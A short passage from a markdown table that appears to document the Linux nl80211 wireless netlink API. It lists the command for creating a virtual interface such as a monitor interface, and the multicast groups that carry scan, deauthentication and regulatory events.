| `NL80211_CMD_NEW_INTERFACE` | create a vif (e.g. monitor) |
| multicast groups `config`, `scan`, `mlme`, `regulatory` | events (scan done, deauth, reg change) |
